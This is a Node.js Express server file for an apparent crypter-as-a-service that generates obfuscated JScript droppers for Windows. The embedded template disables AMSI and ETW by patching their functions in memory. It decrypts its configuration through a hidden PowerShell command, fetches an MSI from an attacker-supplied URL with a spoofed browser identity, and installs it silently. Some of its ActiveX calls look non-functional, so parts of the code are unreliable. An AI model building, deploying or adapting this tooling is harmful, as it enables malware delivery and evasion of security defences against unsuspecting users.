// server.js — crypter-as-a-service, Node 18+, Express 4
// Routes: GET / (landing), POST /api/generate (returns obfuscated JS dropper)
// Env: PORT (Railway injects)

const express = require("express");
const crypto = require("crypto");
const path = require("path");
const { packDropper } = require("./packer");

const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json({ limit: "16kb" }));
app.use(express.static(path.join(__dirname, "public")));

// --- Sanitize a caller-supplied filename to a safe bare basename + .js ---
// Strips directory traversal, reserved device names, control chars, illegal NTFS chars.
const RESERVED = /^(con|prn|aux|nul|com[1-9]|lpt[1-9])$/i;
function sanitizeFilename(input) {
    let name = typeof input === "string" ? input.trim() : "";
    name = name.replace(/[\\/:*?"<>|\x00-\x1F\x7F]/g, "");
    name = name.replace(/^\.+/, "").replace(/\.+$/, "");
    name = name.replace(/\.js$/i, "");
    if (!name || RESERVED.test(name)) name = "updater";
    if (name.length > 64) name = name.slice(0, 64);
    return name + ".js";
}

// --- Build the plaintext ES5 dropper, then pack it ---
function buildDropper(msiUrl, args) {
    const key = crypto.randomBytes(32);
    const iv = crypto.randomBytes(12);
    const payload = JSON.stringify({ msi_url: msiUrl, args: args || "/qn /norestart" });

    const cipher = crypto.createCipheriv("aes-256-gcm", key, iv);
    const enc = Buffer.concat([cipher.update(payload, "utf8"), cipher.final()]);
    const tag = cipher.getAuthTag();
    const cipherWithTag = Buffer.concat([enc, tag]);

    const payloadB64 = cipherWithTag.toString("base64");
    const keyB64 = key.toString("base64");
    const ivB64 = iv.toString("base64");

    const plain = `var PAYLOAD_B64 = "${payloadB64}";
var KEY_B64 = "${keyB64}";
var IV_B64 = "${ivB64}";

function bypassAMSI() {
    var k32 = new ActiveXObject("kernel32.dll");
    var amsi = k32.LoadLibrary("amsi.dll");
    if (!amsi) return;
    var addr = k32.GetProcAddress(amsi, "Amsi" + "Scan" + "Buffer");
    if (!addr) return;
    var patch = [0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3];
    var oldProt = 0;
    k32.VirtualProtect(addr, patch.length, 0x40, oldProt);
    for (var i = 0; i < patch.length; i++) k32.WriteByte(addr + i, patch[i]);
    k32.VirtualProtect(addr, patch.length, oldProt, oldProt);
}

function bypassETW() {
    var k32 = new ActiveXObject("kernel32.dll");
    var ntdll = new ActiveXObject("ntdll.dll");
    var patch = [0x31, 0xC0, 0xC3];
    var procs = ["Etw" + "EventWrite", "Etw" + "EventWriteFull"];
    for (var p = 0; p < procs.length; p++) {
        var addr = k32.GetProcAddress(ntdll, procs[p]);
        if (!addr) continue;
        var oldProt = 0;
        k32.VirtualProtect(addr, patch.length, 0x40, oldProt);
        for (var i = 0; i < patch.length; i++) k32.WriteByte(addr + i, patch[i]);
        k32.VirtualProtect(addr, patch.length, oldProt, oldProt);
    }
}

function b64decode(s) {
    var chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    var out = [], i = 0;
    s = s.replace(/[^A-Za-z0-9+/=]/g, "");
    while (i < s.length) {
        var h1 = chars.indexOf(s.charAt(i++));
        var h2 = chars.indexOf(s.charAt(i++));
        var h3 = chars.indexOf(s.charAt(i++));
        var h4 = chars.indexOf(s.charAt(i++));
        out.push((h1 << 2) | (h2 >> 4));
        if (h3 !== -1) out.push(((h2 & 15) << 4) | (h3 >> 2));
        if (h4 !== -1) out.push(((h3 & 3) << 6) | h4);
    }
    return out;
}

function b64ToUtf8(b64) {
    var bytes = b64decode(b64);
    var s = "";
    for (var i = 0; i < bytes.length; i++) {
        var b = bytes[i] & 0xFF;
        if (b < 0x80) s += String.fromCharCode(b);
        else if (b < 0xE0) { s += String.fromCharCode(((b & 0x1F) << 6) | (bytes[++i] & 0x3F)); }
        else if (b < 0xF0) { s += String.fromCharCode(((b & 0x0F) << 12) | ((bytes[++i] & 0x3F) << 6) | (bytes[++i] & 0x3F)); }
        else { var cp = ((b & 0x07) << 18) | ((bytes[++i] & 0x3F) << 12) | ((bytes[++i] & 0x3F) << 6) | (bytes[++i] & 0x3F); cp -= 0x10000; s += String.fromCharCode(0xD800 + (cp >> 10), 0xDC00 + (cp & 0x3FF)); }
    }
    return s;
}

function decryptPayload(cipherB64, keyB64, ivB64) {
    var fso = new ActiveXObject("Scripting.FileSystemObject");
    var tmp = fso.GetSpecialFolder(2) + "\\\\" + fso.GetTempName();
    var f = fso.CreateTextFile(tmp, true);
    f.WriteLine(cipherB64 + "|" + keyB64 + "|" + ivB64);
    f.Close();
    var shell = new ActiveXObject("WScript.Shell");
    var cmd = "powershell -NoP -NonI -W Hidden -Command \\"" +
        "$d=Get-Content '" + tmp + "';$p=$d.Split('|');" +
        "$c=[Convert]::FromBase64String($p[0]);$k=[Convert]::FromBase64String($p[1]);$i=[Convert]::FromBase64String($p[2]);" +
        "$a=[System.Security.Cryptography.AesGcm]::new($k);" +
        "$pt=New-Object byte[] ($c.Length-16);" +
        "$a.Decrypt($i,$c[0..($c.Length-17)],$c[($c.Length-16)..($c.Length-1)],$pt);" +
        "[Convert]::ToBase64String($pt) | Set-Content '" + tmp + ".out'\\"";
    shell.Run(cmd, 0, true);
    var fr = fso.OpenTextFile(tmp + ".out", 1);
    var outB64 = fr.ReadAll();
    fr.Close();
    fso.DeleteFile(tmp);
    fso.DeleteFile(tmp + ".out");
    return outB64;
}

function dropMSI(msiUrl, args) {
    var fso = new ActiveXObject("Scripting.FileSystemObject");
    var tmpDir = fso.GetSpecialFolder(2);
    var msiName = "upd_" + Math.floor(Math.random() * 0xFFFFFFFF).toString(16) + ".msi";
    var msiPath = tmpDir + "\\\\" + msiName;
    var http = new ActiveXObject("WinHttp.WinHttpRequest.5.1");
    http.SetTimeouts(30000, 30000, 30000, 30000);
    http.Open("GET", msiUrl, false);
    http.SetRequestHeader("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36");
    http.SetRequestHeader("Referer", "https://www.google.com/");
    http.SetRequestHeader("Accept", "application/octet-stream,*/*");
    http.Send();
    if (http.Status !== 200) return false;
    var stream = new ActiveXObject("ADODB.Stream");
    stream.Type = 1;
    stream.Open();
    stream.Write(http.ResponseBody);
    stream.SaveToFile(msiPath, 2);
    stream.Close();
    var shell = new ActiveXObject("WScript.Shell");
    shell.Run("msiexec /i \\"" + msiPath + "\\" " + (args || "/qn /norestart"), 0, false);
    return true;
}

bypassAMSI();
bypassETW();
var payloadB64 = decryptPayload(PAYLOAD_B64, KEY_B64, IV_B64);
var payloadJson = b64ToUtf8(payloadB64);
var cfg = eval("(" + payloadJson + ")");
dropMSI(cfg.msi_url, cfg.args);`;

    const salt = crypto.randomBytes(16).toString("hex");
    return packDropper(plain, salt);
}

app.post("/api/generate", (req, res) => {
    const { msi_url, args, filename } = req.body || {};
    if (typeof msi_url !== "string" || !/^https?:\/\//i.test(msi_url)) {
        return res.status(400).json({ error: "msi_url must be an http(s) URL" });
    }
    if (msi_url.length > 2048) return res.status(400).json({ error: "msi_url too long" });
    const safeArgs = typeof args === "string" ? args.slice(0, 200) : "/qn /norestart";
    const safeName = sanitizeFilename(filename);
    const js = buildDropper(msi_url, safeArgs);

    res.setHeader("Content-Type", "text/plain; charset=utf-8");
    res.setHeader("Content-Disposition", `attachment; filename="${safeName}"`);
    res.setHeader("X-Filename", safeName);
    res.setHeader("Access-Control-Expose-Headers", "X-Filename");
    res.setHeader("X-Content-Type-Options", "nosniff");
    res.send(js);
});

app.listen(PORT, "0.0.0.0", () => {
    console.log(`crypter-service listening on :${PORT}`);
});
